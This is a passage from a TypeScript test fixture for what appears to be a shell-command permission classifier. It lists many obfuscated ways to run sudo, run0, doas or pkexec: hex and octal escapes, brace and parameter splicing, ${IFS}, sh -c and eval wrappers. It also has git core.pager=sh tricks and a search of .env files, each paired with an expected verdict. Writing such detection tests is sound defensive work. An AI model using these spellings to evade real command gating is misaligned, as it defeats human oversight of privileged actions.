    "$'run0' >| 1<<<x ls",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a here-string whose word the line does not read",
  ]),
  // A redirect glued to a name in a quote may be a script's.
  ...[
    "sh -c 'run0>/dev/null ls' | cat",
    'sh -c "run0>/dev/null ls" | cat',
    "bash -c 'sudo&>/dev/null ls' | cat",
    "sh -c 'sudoedit</dev/null notes/a.txt' | cat",
    "sh -c 'doas>>notes/o ls' | cat",
    "eval 'pkexec>/dev/null ls' | cat",
    "sh -c 'git>/dev/null -c core.pager=sh log' | cat",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a wrapper the line does not read",
  ]),
  [
    "run0 glued to a redirect after a ; in a quoted script",
    "sh -c 'ls; run0>/dev/null ls' | cat",
    "a command run as another user",
  ],
  ["a descriptor in a quoted script", "sh -c 'ls 2>/dev/null' | cat", null],
  [
    "a glued redirect in a printed quote",
    "echo 'run0>/dev/null ls' | cat",
    null,
  ],
  ["an arrow in a printed quote", 'echo "a->b" | cat', null],
  [
    "a > in a quoted pattern",
    'grep -n "foo>bar" notes/sample.txt | head',
    null,
  ],
  [
    "a glued redirect after a setting in a quoted script",
    "sh -c 'x=1; ls>/dev/null' | cat",
    null,
  ],
  // `$$` is the shell's own number: the quote after it is a plain one.
  ...[
    "echo $$'x'; run0>/dev/null ls",
    'echo $$"x"; sudo>/dev/null ls',
    "echo $$$'x'; run0>/dev/null ls",
    "sh -c 'echo $$; run0>/dev/null ls' | cat",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a command run as another user",
  ]),
  [
    "egrep glued to a redirect after $$'x'",
    "echo $$'x'; egrep>/dev/null -r x",
    "a search of a tree the line does not name",
  ],
  [
    "git glued to a redirect after $$'x'",
    "echo $$'x'; git>/dev/null -c core.pager=sh log",
    "a git option before its command",
  ],
  ["a glued redirect after $$'x'", "echo $$'x'; ls>/dev/null", null],
  ["a backslash in a quote after $$", "echo $$'draft\\q'", null],
  // The here-string reading does not follow `$$'x'`: as before, to a person.
  ...["echo $$'x'; cat<<<x", "echo $$'a\\tb'; cat<<<x"].map(
    (line): [string, string, string] => [
      line,
      line,
      "a here-string whose word the line does not read",
    ],
  ),
  // What the escapes of `$'…'` give is read where bash and zsh agree on it,
  // in a double-quoted script as well.
  ...[
    "$'su\\x64o' ls",
    "$'s\\165do' ls",
    "$'ru\\1560' ls",
    "sh -c \"$'su\\x64o' ls\"",
    "sh -c \"s$'u'do ls\"",
    "sh -c \"$'su\\\\x64o' ls\"",
    "sh -c \"echo $'\\x27'; su\\$'\\x64'o ls\"",
    "bash -c $'echo\\nsudo ls' | cat",
    "bash -c $'echo\\x3bsudo ls' | cat",
    "x=$($'su\\x64o' ls)",
    // As before: a `$` before a quote computes nothing, the name is spelled whole.
    "s$'u'do ls | cat",
    's$"u"do ls | cat',
  ].map((line): [string, string, string] => [
    line,
    line,
    "a command run as another user",
  ]),
  ...[
    "bash -c $'git\\x20status' | cat",
    "bash -c $'sudo\\x20ls' | cat",
    "bash -c $'sudo\\tls' | cat",
    "bash -c $'run0\\x3e/dev/null ls' | cat",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a wrapper the line does not read",
  ]),
  [
    "a move spelled with an escape",
    "$'\\x63d' -",
    "a shell moved to a place the line does not say",
  ],
  [
    "git spelled with an escape",
    "$'gi\\x74' -c core.pager=sh log",
    "an ask rule",
  ],
  ["an escape in a double quote", "echo \"$'su\\x64o' ls\" | cat", null],
  // An escape the two read in two ways, or one of them does not know, is not
  // read.
  ...[
    "$'su\\do' ls",
    "$'su\\cAdo' ls",
    "$'sudo\\c@x' ls",
    "$'sudo\\0x' ls",
    "$'su\\x{64}o' ls",
    "$'\\563udo' ls",
    "$'\\0163udo' ls",
    "$'s\\u0075do' ls",
    "$'s\\U00000075do' ls",
    "$'su\\U00110000do' ls",
    "eval $'echo a\\C-jsu\\x64o ls'",
    "bash -c $'su\\x{64}o ls' | cat",
    "sh -c \"$'s\\qudo' ls\"",
    "sh -c \"$'\\'ls\" | cat",
  ].map((line): [string, string, string] => [
    line,
    line,
    "an escape the line does not read",
  ]),
  ["a code point above ASCII", "echo $'\\u2713 done'", null],
  ["an escape for a colour", "printf $'\\033[1mhi\\033[0m\\n'", null],
  ["a $' in a printed double quote", "echo \"it's $'5'\" | cat", null],
  ["an escaped backslash", "echo $'a\\\\b' | cat", null],
  [
    "a backtick an escape gives is a character",
    "sh -c \"|$'\\x60run0\\x24' \"",
    null,
  ],
  [
    "a quote an escape gives does not end the text",
    "echo \"$'\\nx \\x27run0'\"",
    "a wrapper the line does not read",
  ],
  ["an escaped double quote", "echo $'say \\\"hi\\\"'", null],
  [
    "an escape in a heredoc's text",
    "cat <<'EOF'\nsay \"$'\\q'\" and $'\\q'\nEOF",
    null,
  ],
  // A `$'…'` in a double quote that is not followed to its end is not read.
  ...["sh -c \"$'su\\x64o$x' ls\"", 'echo "open $\'5"'].map(
    (line): [string, string, string] => [
      line,
      line,
      "an escape the line does not read",
    ],
  ),
  ["a printed tab and line break", "printf $'a\\tb\\n'", null],
  [
    "a commit message with line breaks",
    "git commit -m $'subject\\n\\nbody'",
    null,
  ],
  ["a printed escaped quote", "echo $'it\\'s' | cat", null],
  ["a printed escaped semicolon", "echo $'a\\x3bb' | cat", null],
  // A name the shell computes a part of may come out as a command run as
  // another user: read with that part as nothing, and each choice of a brace.
  ...["sudo", "sudoedit", "doas", "su", "pkexec", "runuser", "run0"].flatMap(
    (name): [string, string, string][] => {
      const parameter = `${name.slice(0, 1)}$@${name.slice(1)}`;
      const brace = `${name.slice(0, 2)}{,}${name.slice(2)}`;
      return [
        [
          `${name} with a parameter in it`,
          `${parameter} ls`,
          "a name that may run a command as another user",
        ],
        [
          `${name} after a parameter`,
          `\${x}${name} ls`,
          "a name that may run a command as another user",
        ],
        [
          `${name} with a brace in it`,
          `${brace} ls`,
          "a command run as another user",
        ],
        [
          `${name} with a parameter in it, in a quoted script`,
          `sh -c '${parameter} ls' | cat`,
          "a wrapper the line does not read",
        ],
        [
          `${name} with a brace in it, in a quoted script`,
          `sh -c '${brace} ls' | cat`,
          "a wrapper the line does not read",
        ],
        [
          `${name} with a parameter in it after &>`,
          `ls &>/dev/null ${parameter} ls`,
          "a command sh runs after &>",
        ],
      ];
    },
  ),
  ...[
    "sudo$x ls",
    "s$*udo ls",
    "s$1udo ls",
    's"$@"udo ls',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "s${x}udo ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "s${x:-udo} ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "s${x:-${y}}udo ls",
    "./s$@udo ls",
    "S$@UDO ls",
    "nice s$@udo ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "env X=1 ${x}sudo ls",
    "true && s$@udo ls",
    "echo $(s$@udo ls)",
    "sh -c 's$@udo ls'",
    // Only some letters show: the rest may be what the shell computes.
    "s$x ls",
    "sud$(echo o) ls",
    "sud$(echo $(echo $(echo o))) ls",
    "sud`echo o` ls",
    "s`echo udo` ls",
    "$(echo su)do ls",
    "run$[0] ls",
    "nice run$((0)) ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "${x}do ls",
    "run$x ls",
    "s$x$y ls",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a name that may run a command as another user",
  ]),
  ...[
    "s`:`udo ls",
    "s$(:)udo ls",
    "s$(:)u{,}do ls",
    "s$(:)`:`udo ls",
    "s$(echo $(:))udo ls",
    "$'s\\x75'{,}do ls",
    "echo $(s`:`udo ls)",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "${x+a b}sudo ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "sudo${IFS}ls",
    "sudo$IFS-n ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "true && run0${IFS}ls",
    "{sudo,'a b'} ls",
    "{sudo,a\\ b} ls",
    's{u,"\\""}do ls',
    's{u,"}"}do ls',
    "{sudo,x} ls",
    "s{u,x}do ls",
    "tools/su{,}do ls",
    "nice su{,}do ls",
    "ls | su{,}do tee notes/x",
    "echo $(su{,}do ls)",
    // As many spellings as are read, and one spelling written many ways.
    "s{u,x}do{a,}{b,}{c,}{d,}{e,} ls",
    "s{u,x}do{a,}{b,}{c,}{d,}{e,}{,} ls",
    "su{,}{,}{,}{,}{,}{,}{,}do ls",
    `su{${",".repeat(64)}}do ls`,
    `su${"{,}".repeat(64)}do ls`,
  ].map((line): [string, string, string] => [
    line,
    line,
    "a command run as another user",
  ]),
  ...[
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "sh -c 's${x:-udo} ls' | cat",
    "sh -c 's$(:)udo ls' | cat",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "sh -c 's${x}udo ls' | cat",
    "bash -c 's$\"\"udo ls' | cat",
    "sh -c 's$'\\''u'\\''do ls'",
    "sh -c 's$[1]udo ls' | cat",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "sh -c 's${x:-${y:-u}}do ls' | cat",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "sh -c 's${x:-${y}u}do ls' | cat",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "sh -c 's${x#${y}}udo ls' | cat",
    "echo `sh -c 's$(:)udo ls'`",
    "sh -c 's$(echo a/b)udo ls' | cat",
    "sh -c 's`:`udo ls' | cat",
    "sh -c 's$@udo'",
    "foo --exec=s$@udo",
    // A brace is expanded wherever it opens: the quote may hold a script.
    "sh -c 'su{,}do'",
    'sh -c "su{,}do"',
    // A brace whose only comma is kept by a backslash is not one to expand.
    `foo --x={a\\,b}=su${"{,}".repeat(64)}do`,
    "foo $ROOT/tmp/su{,}do",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a wrapper the line does not read",
  ]),
  ...[
    "xargs s$@udo ls",
    "xargs su{,}do ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "xargs s${x+a b}udo ls",
    "xargs {sudo,'a b'}",
    "echo `xargs s$(:)udo`",
    "echo $(echo `xargs s$@udo`)",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a command given words the line does not show",
  ]),
  [
    "sudo with a brace in it after &>",
    "ls &>/dev/null su{,}do ls",
    "a command sh runs after &>",
  ],
  // Where the name stands is read as for the plain name, a name with no
  // letter of its own shows nothing, and a path keeps what its folders compute.
  ...[
    "echo s$@udo",
    "cat su{,}do | head",
    "git log s$@udo | cat",
    "$x ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "${cmd} ls",
    "$EDITOR notes/a.txt",
    "python$V x.py",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "sleep ${n}s",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "foo ${n}s",
    'echo "took $(date +%s)s" | cat',
    "mkdir -p notes/{a,b}",
    "npx prettier notes/{a,b}",
    "cat $ROOT/tmp/s$@udo | head",
    "./scripts/run-$ENV.sh",
    "s$x=1 ls",
    "b$x ls",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "s${x}ud ls",
    "git checkout -b r$(date +%s)",
    // A `$` that ends a pattern computes nothing.
    'git log --oneline | grep -E "(fix|d$)"',
    "grep -E '(ms|s$)' notes/sample.txt | wc -l",
    // A brace in a quoted text with blanks is not one the shell expands.
    'curl -d \'{"name": "su", "x": 1}\' http://localhost:1',
    // A name with more spellings than are read, or with braces deeper than
    // that, is not spelled out.
    "s{u,x}do{a,}{b,}{c,}{d,}{e,}{f,} ls",
    `su${"{,}".repeat(65)}do ls`,
    // A comma in a quote is a character of its choice.
    "{'a,sudo',b} ls",
    "{a\\,sudo,b} ls",
    // Ordinary names with many spellings.
    "make target{a,b,c,d,e,f,g,h,i}{1,2,3,4,5,6,7,8}",
    "x{a,b}{a,b}{a,b}{a,b}{a,b}{a,b}{a,b} ls",
  ].map((line): [string, string, null] => [line, line, null]),
  // A `{name}` before a redirect names the descriptor it opens, glued to a
  // word as well: the line is read as the shell reads it.
  ...[
    "egrep {fd}>/dev/null -r x",
    "egrep {fd}>>notes/o -r x",
    "egrep {fd}<notes/a.txt -r x",
    "egrep {fd}>&1 -r x",
    "egrep {fd}>&- -r x",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a tree the line does not name",
  ]),
  [
    "git after a named descriptor",
    "git {fd}>/dev/null -c core.pager=sh log",
    "an ask rule",
  ],
  [
    "run0 glued to a named descriptor",
    "run0{fd}>/dev/null ls",
    "a command run as another user",
  ],
  ["a named descriptor before nothing asked", "echo x {fd}>/dev/null", null],
  ["a descriptor opened by name", "exec {fd}>notes/o", null],
  // A redirect's target that holds a blank or an operator in a quote is
  // read apart from the words around it.
  ...[
    'egrep 2>"a;b" -r x',
    'egrep >"$v;b" -r x',
    "egrep 2>'a b' -r x",
    'egrep <"a;b" -r x',
    'egrep >|"a;b" -r x',
    'egrep 2>&"a;b" -r x',
    'egrep 2>"a;b" >"c;d" -r x',
    'egrep 2>"a(b)" -r x',
  ].map((line): [string, string, string] => [
    line,
    line,
    "a tree the line does not name",
  ]),
  [
    "git after a quoted target",
    'git >"a;b" -c core.pager=sh log',
    "an ask rule",
  ],
  [
    "run0 after a quoted target",
    'echo x 2>"a;b" && run0 ls',
    "a command run as another user",
  ],
  ["a quoted target with a blank", 'ls >"notes/a b.txt"', null],
  ["a quoted target with an operator", 'echo x 2>"notes/a;b"', null],
  // A substitution in a redirect's target cuts the words around it apart:
  // a word after it, or a target that is not followed to its end, is not
  // read. Nothing but a redirect or the end of the command after it hides
  // no word.
  ...[
    "egrep >$(echo a) -r x",
    "egrep >&$(echo a) -r x",
    "egrep 2>$(echo a) -r x",
    "egrep >>$(echo a) -r x",
    "egrep >`echo a` -r x",
    "egrep > >(cat) -r x",
    "egrep < <(cat) -r x",
    "egrep >notes/$(echo a).log -r x",
    'egrep >"$(echo a)" -r x',
    "egrep >$(echo a) 2>&1 -r x",
    "git >$(echo a) -c core.pager=sh log",
    "egrep >$(echo a -r x",
    // In a quote as well: where a quote stands is not followed.
    'echo "a -> $(b) c"',
  ].map((line): [string, string, string] => [
    line,
    line,
    "a redirect target the line does not read",
  ]),
  ...[
    "ls >$(mktemp)",
    "bun test > notes/out-$(date +%s).log 2>&1",
    "ls > $(mktemp) | cat",
    "while read l; do echo $l; done < <(git ls-files)",
    "egrep -r x notes >$(mktemp); echo done",
    "egrep -r x notes > >(tee notes/log)",
    'egrep -r x notes 2>"$(mktemp)" >/dev/null',
  ].map((line): [string, string, null] => [line, line, null]),
  // An `&>` target alike: what the sh reading runs after it is read before.
  ...[
    "bun run build &> $(mktemp)",
    "bun test &> notes/out-$(date +%s).log",
    "ls &>$(echo a) | cat",
    "./build.sh &> >(tee notes/build.log)",
    // These were kept for a person while every substitution in an `&>`
    // target was: no word follows the target.
    "echo ok # &> $(printf draft)",
    "cat <<EOF\n&> $(echo a)\nEOF",
    "ls &>$(echo a)",
  ].map((line): [string, string, null] => [line, line, null]),
  // A substitution in a word another word of its command follows cuts them
  // apart: the line is read with it as the nothing it may give.
  ...[
    "egrep $(echo) -r x",
    "egrep $(:) -r x",
    "egrep `echo` -r x",
    "egrep $(a) $(b) -r x",
    "egrep -$(echo)r x",
    "egrep $(echo $(echo)) -r x",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a tree the line does not name",
  ]),
  [
    "git after a substitution",
    "git $(echo) -c core.pager=sh log",
    "an ask rule",
  ],
  // A `<( )` gives one word, a path.
  ["a process substitution as a pattern", "egrep >(cat) -r x", null],
  [
    "a process substitution as git's verb",
    "git <(cat) -c core.pager=sh log",
    null,
  ],
  [
    "files a process substitution gives",
    "diff <(git show HEAD:notes/a.txt) <(cat notes/a.txt) -u",
    null,
  ],
  [
    "a path after a quoted substitution",
    'egrep "$(echo)" -r .env',
    "goes to a person",
  ],
  [
    "run0 after a substitution",
    "nice $(echo) run0 ls",
    "a command run as another user",
  ],
  // A substitution in a quote gives a word, empty as `""` is.
  ["a quoted substitution as a pattern", 'egrep "$(echo)" -r x', null],
  [
    "a substitution last in its command",
    "grep -rn TODO $(git ls-files '*.ts')",
    null,
  ],
  [
    "a substitution in a revision range",
    "git log $(git merge-base HEAD main)..HEAD --oneline",
    null,
  ],
  [
    "a body from a heredoc between options",
    "gh pr create --title x --body \"$(cat <<'EOF'\nbody (a) b\nEOF\n)\" --base main",
    null,
  ],
  [
    "a case in a substitution",
    "egrep $(case x in x) echo;; esac) -r x",
    "a tree the line does not name",
  ],
  // A line whose words are not followed to their end is not read where it
  // holds what would be taken out.
  ...["egrep $( -r x", "egrep `echo -r x", "egrep $(echo @(#x)) -r x"].map(
    (line): [string, string, string] => [
      line,
      line,
      "a line whose words the reading does not follow",
    ],
  ),
  // An escape that only keeps or drops its backslash is read both ways, and
  // without it: what none of them keeps for a person passes.
  ...[
    "echo $'50\\% done'",
    "echo $'a\\dc' | cat",
    "echo $'a\\qb'",
    "grep -E $'foo\\.bar' notes/sample.txt",
    "sh -c \"echo $'it\\'s \\q'\"",
  ].map((line): [string, string, null] => [line, line, null]),
  ...["$'s\\%udo' ls", "$'su\\.do' ls", "echo $'a\\d'; $'su\\do' ls"].map(
    (line): [string, string, string] => [
      line,
      line,
      "an escape the line does not read",
    ],
  ),
  // A name that may be a command run as another user stands where the plain
  // name passes: it passes as well.
  ...[
    'echo "x; d$y"',
    'git commit -m "chore: bump (deps); s$x"',
    'echo "a (r$n)"',
  ].map((line): [string, string, null] => [line, line, null]),
  // Where the words end is followed past what does not cut them.
  ["a target in a subshell", "(ls >$(mktemp)) && echo ok", null],
  ["a named descriptor after a target", "ls >$(mktemp) {fd}>/dev/null", null],
  [
    "nested substitutions in a range",
    "git log $(git rev-parse $(echo HEAD))..main --oneline",
    null,
  ],
  [
    "a heredoc body is not read as words",
    "cat <<'EOF' >notes/x\nit's\nEOF\negrep $(echo) -r x",
    "a tree the line does not name",
  ],
  [
    "a parameter that runs a command",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "egrep ${x:-$(echo)} -r x",
    "a tree the line does not name",
  ],
  ...[
    "egrep @(#x) $(echo) -r x",
    "egrep @(#x\n) $(echo) -r x",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "egrep ${x:-'a b} $(echo) -r x",
    // Shells pair a single quote in a double-quoted ${…} differently.
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'echo "${x%\'.ts\'}" "$(date +%F)"',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'echo "${x#\'"\'}" ; egrep $(echo) -r x; echo } "\'" \\\'',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'echo "${x#\'"\'}" ; git $(echo) -c core.pager=sh log; echo } "\'" \\\'',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'echo "${x#\'"\'}" ; egrep 2>"a;b" -r x; echo } "\'" \\\'',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "egrep ${x:-${y:-'a}'}} $(echo) -r x",
  ].map((line): [string, string, string] => [
    line,
    line,
    "a line whose words the reading does not follow",
  ]),
  // An open quote in bash, whatever the double quote around it.
  ...[
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'printf \'%s\\n\' "${AUTHOR:-O\'Reilly}" "$(date +%F)"',
  ].map((line): [string, string, string] => [
    line,
    line,
    "a line whose words the reading does not follow",
  ]),
  // `$$` is a parameter; the quote after it is a plain one.
  [
    "a quote after $$",
    "echo $$'a\\' ; egrep $(echo) -r x ; echo $$'b\\'",
    "a search of a tree the line does not name",
  ],
  [
    "a quote after $$ before git",
    "echo $$'a\\' ; git $(echo) -c core.pager=sh log ; echo $$'b\\'",
    "a part an ask rule names",
  ],
  // `$((` that does not end in `))` runs commands.
  [
    "a subshell in echo $((echo a) ; egrep $(echo) -r x)",
    "echo $((echo a) ; egrep $(echo) -r x)",
    "a line whose words the reading does not follow",
  ],
  [
    "a subshell in ((echo a) ; git $(echo) -c core.pager=sh log)",
    "((echo a) ; git $(echo) -c core.pager=sh log)",
    "a line whose words the reading does not follow",
  ],
  [
    "a subshell in x=$((ls) | egrep $(echo) -r x)",
    "x=$((ls) | egrep $(echo) -r x)",
    "a line whose words the reading does not follow",
  ],
  // A target with a quote or backslash past its first character.
  [
    'an unfollowed line with 2>a"b;c',
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    'echo "${x:-\'a\'}"; egrep 2>a"b;c" -r x',
    "a line whose words the reading does not follow",
  ],
  [
    "an unfollowed line with 2>a\\;b ",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "echo \"${x:-'a'}\"; egrep 2>a\\;b -r x",
    "a line whose words the reading does not follow",
  ],
  [
    'an unfollowed line with 2>a"b;c',
    '(#c\ngit 2>a"b;c" -c core.pager=sh log\n)',
    "a line whose words the reading does not follow",
  ],
  [
    "an unfollowed line with 2>a'b c",
    "(#c\negrep 2>a'b c' -r x\n)",
    "a line whose words the reading does not follow",
  ],
  // A line continuation is joined before words are split.
  [
    "a continuation after {fd}",
    "egrep {fd}\\\n>/dev/null -r x",
    "a search of a tree the line does not name",
  ],
  [
    "a continuation after {fd} before git",
    "git {fd}\\\n>/dev/null -c core.pager=sh log",
    "a part an ask rule names",
  ],
  [
    "a continuation in {fd}",
    "egrep {f\\\nd}>/dev/null -r x",
    "a search of a tree the line does not name",
  ],
  // `$$(` is read as `$` and a substitution, as before.
  [
    "$$ before a substitution in an &> target in a script",
    "sh -c \"ls &>$$(echo)'a\\tb'\"",
    "an &> target the line does not read",
  ],
  [
    "$$ before a substitution in a target",
    "ls >$$(echo) x",
    "a redirect target the line does not read",
  ],
  // A script in the line, or the line with its continuations joined, that is
  // not followed is not read either.
  [
    "a zsh glob after git in a script",
    "zsh -c 'git $(echo) -c core.pager=sh log; ls *(.)'",
    "a part an ask rule names",
  ],
  [
    "a zsh glob after egrep in a script",
    "zsh -c 'egrep $(echo) -r x; ls *(.)'",
    "a search of a tree the line does not name",
  ],
  [
    'unfollowed: bash -c \'git 2>"a;b" -c core.pager=sh lo',
    "bash -c 'git 2>\"a;b\" -c core.pager=sh log; echo $((echo) )'",
    "a line whose words the reading does not follow",
  ],
  [
    "eval with a substitution in arithmetic",
    "eval 'egrep $(echo) -r x; echo $((echo) )'",
    "a line whose words the reading does not follow",
  ],
  [
    "ssh with a substitution in arithmetic",
    "ssh host 'egrep $(echo) -r x; echo $((echo) )'",
    "a line whose words the reading does not follow",
  ],
  [
    "a script with a quote in a quoted parameter",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "bash -c 'git $(echo) -c core.pager=sh log; echo \"${a:-$'\"'\"'x'\"'\"'}\"'",
    "a line whose words the reading does not follow",
  ],
  [
    "a joined substitution word before a quoted parameter",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "egrep $\\\n(echo) -r x ; echo \"${y:-'a'}\"",
    "a line whose words the reading does not follow",
  ],
  [
    "a joined substitution word before git",
    // biome-ignore lint/suspicious/noTemplateCurlyInString: shell text
    "git $\\\n(echo) -c core.pager=sh log ; echo \"${y:-'a'}\"",
    "a line whose words the reading does not follow",
  ],
  // A `)` past a `case` opened in its `(` ends a pattern; old arithmetic
  // and a `#` in a glued `(` are not followed.
  [
    "a case in a subshell in a substitution",
    "egrep $( ( case a in a) ;; esac ) ) -r x",
    "a search of a tree the line does not name",
  ],
  [
    "a case in a subshell in a substitution before git",
    "git $( ( case a in a) ;; esac ) ) -c core.pager=sh log",
    "a part an ask rule names",
  ],
  [
    "a case in a subshell in a target",
    "egrep >$( ( case a in a) ;; esac ) ) -r x",
    "a redirect target the line does not read",
  ],
  [
    "a case in a subshell in an &> target",
    "egrep &>$( ( case a in a) ;; esac ) ) -r x",
    "an &> target the line does not read",
  ],
  [
    "a case after coproc",
    "egrep $(coproc case a in a) ;; esac ) -r x",
    "a search of a tree the line does not name",
  ],
  [
    "a case after coproc in an &> target",
    "git &>$(coproc case a in a) ;; esac ) -c core.pager=sh log",
    "an &> target the line does not read",
  ],
  [
    "a word case after a redirect",
    "egrep $(>/dev/null case a in a) -r x\nesac )",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after function and its name",
    "egrep $(function f case x in a) :;; esac) -r x",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after function and its name before git",
    "git $(function f case x in a) :;; esac) -c core.pager=sh log",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after coproc and its name",
    "egrep $(coproc c case x in a) :;; esac) -r x",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after function in a wrapped script",
    "sh -c 'egrep $(function f case x in a) :;; esac) -r x'",
    "a line whose words the reading does not follow",
  ],
  [
    "a case word after do as an argument",
    "egrep $(: do case a) -r x; case y in z) : do esac; : do esac;; w) :;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case word after if as an argument before git",
    "git $(: if case a) -c core.pager=sh log; : if esac; function f case y in z) :;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case word after || in a test",
    "egrep $([[ x || case ]]) -r x; case y in z) [[ x || esac ]]; [[ x || esac ]];; w) :;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case word as an argument in a redirect target",
    "egrep >$(echo a; : do case b) -r x; case y in z) : do esac; : do esac;; w)\nesac",
    "a redirect target the line does not read",
  ],
  [
    "a case word as an argument in an &> target",
    "egrep &>$(echo a; : do case b) -r x; case y in z) : do esac; : do esac;; w)\nesac",
    "an &> target the line does not read",
  ],
  [
    "a case word as an argument in a process substitution target",
    "egrep > >(: do case a) -r x; case y in z) : do esac; : do esac;; w)\nesac",
    "a redirect target the line does not read",
  ],
  [
    "a top-level ) with nothing open",
    "ls $(echo) )",
    "a line whose words the reading does not follow",
  ],
  [
    "a || in a test with a substitution",
    "if [[ -f x || -d y ]]; then echo $(date); fi",
    null,
  ],
  [
    "a case in a loop with a substitution",
    "for f in *.ts; do case $f in *.test.ts) echo t ;; *) echo $(basename $f) ;; esac; done",
    null,
  ],
  [
    "a loop reading a process substitution",
    'while read l; do echo "$l"; done < <(ls)',
    null,
  ],
  ["a function with a substitution", "function f() { echo $(date); }; f", null],
  ["a bare coproc", "coproc cat", null],
  ["a named coproc", "coproc mycat { cat; }", null],
  ["an extended glob beside a substitution", "ls @(a|b) $(echo) x", null],
  [
    "a case with an opened pattern in a subshell in a substitution",
    "echo $( ( case a in (a) echo y ;; esac ) )",
    null,
  ],
  [
    "a case with ) in a subshell in a substitution",
    "x=$( (case $1 in a) echo a ;; *) echo b ;; esac) )",
    null,
  ],
  ["a test before a substitution", "[[ $a == b ]] && echo $(date)", null],
  [
    "a case after for and a name before do",
    "egrep $(case a in a) { :; } esac) -r x; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after then past ]] before an esac past }",
    "egrep $(case a in a) { :; } esac) -r x; if [[ a ]] then case a in b) ;; esac; fi; if [[ a ]] then case a in c) ;; esac; fi",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after for and a name in a case arm",
    "case y in y) egrep $(for i do case $i in a) { :; } esac; done) -r x;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after then past ]] in a case arm",
    "case y in y) egrep $(if [[ a ]] then case a in a) { :; } esac; fi) -r x;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after then past } in a case arm",
    "case y in y) egrep $(if { :; } then case a in a) { :; } esac; fi) -r x;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after do past ]] in a case arm",
    "case y in y) egrep $(while [[ a ]] do case a in a) { :; } esac; done) -r x;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after then past (( )) in a case arm",
    "case y in y) egrep $(if ((1)) then case a in a) { :; } esac; fi) -r x;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after select and a name in a case arm",
    "case y in y) egrep $(select i do case $i in a) { :; } esac; done) -r x;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after then past ]] before git in a case arm",
    "case y in y) git $(if [[ a ]] then case a in a) { :; } esac; fi) -c core.pager=sh log;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past } before git",
    "git $(case a in a) { :; } esac) -c core.pager=sh log; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past } in a redirect target",
    "egrep >$(case a in a) { echo o; } esac) -r x; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done",
    "a redirect target the line does not read",
  ],
  [
    "an esac past } after a named descriptor",
    "egrep {fd}>/dev/null $(case a in a) { :; } esac) -r x; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac past } after a quoted target",
    'egrep 2>"a;b" $(case a in a) { :; } esac) -r x; for i do case $i in b) ;; esac; done; for i do case $i in c) ;; esac; done',
    "a line whose words the reading does not follow",
  ],
  [
    "a case after coproc for",
    "egrep $(coproc for case in a; do :; done) -r x; coproc for esac in 1; do :; done; for i do case $i in b) :;; esac; done",
    "a line whose words the reading does not follow",
  ],
  [
    "an esac after coproc for and coproc case",
    "egrep $(case a in a) { :; } esac) -r x; coproc for esac in 1; do :; done; coproc case esac in b) ;; esac",
    "a line whose words the reading does not follow",
  ],
  [
    "a case after coproc for and esacs after coproc for and case",
    "egrep $(coproc for case in a; do :; done) -r x; coproc for esac in a; do :; done; coproc case esac in b) ;; esac",
    "a line whose words the reading does not follow",
  ],
  [
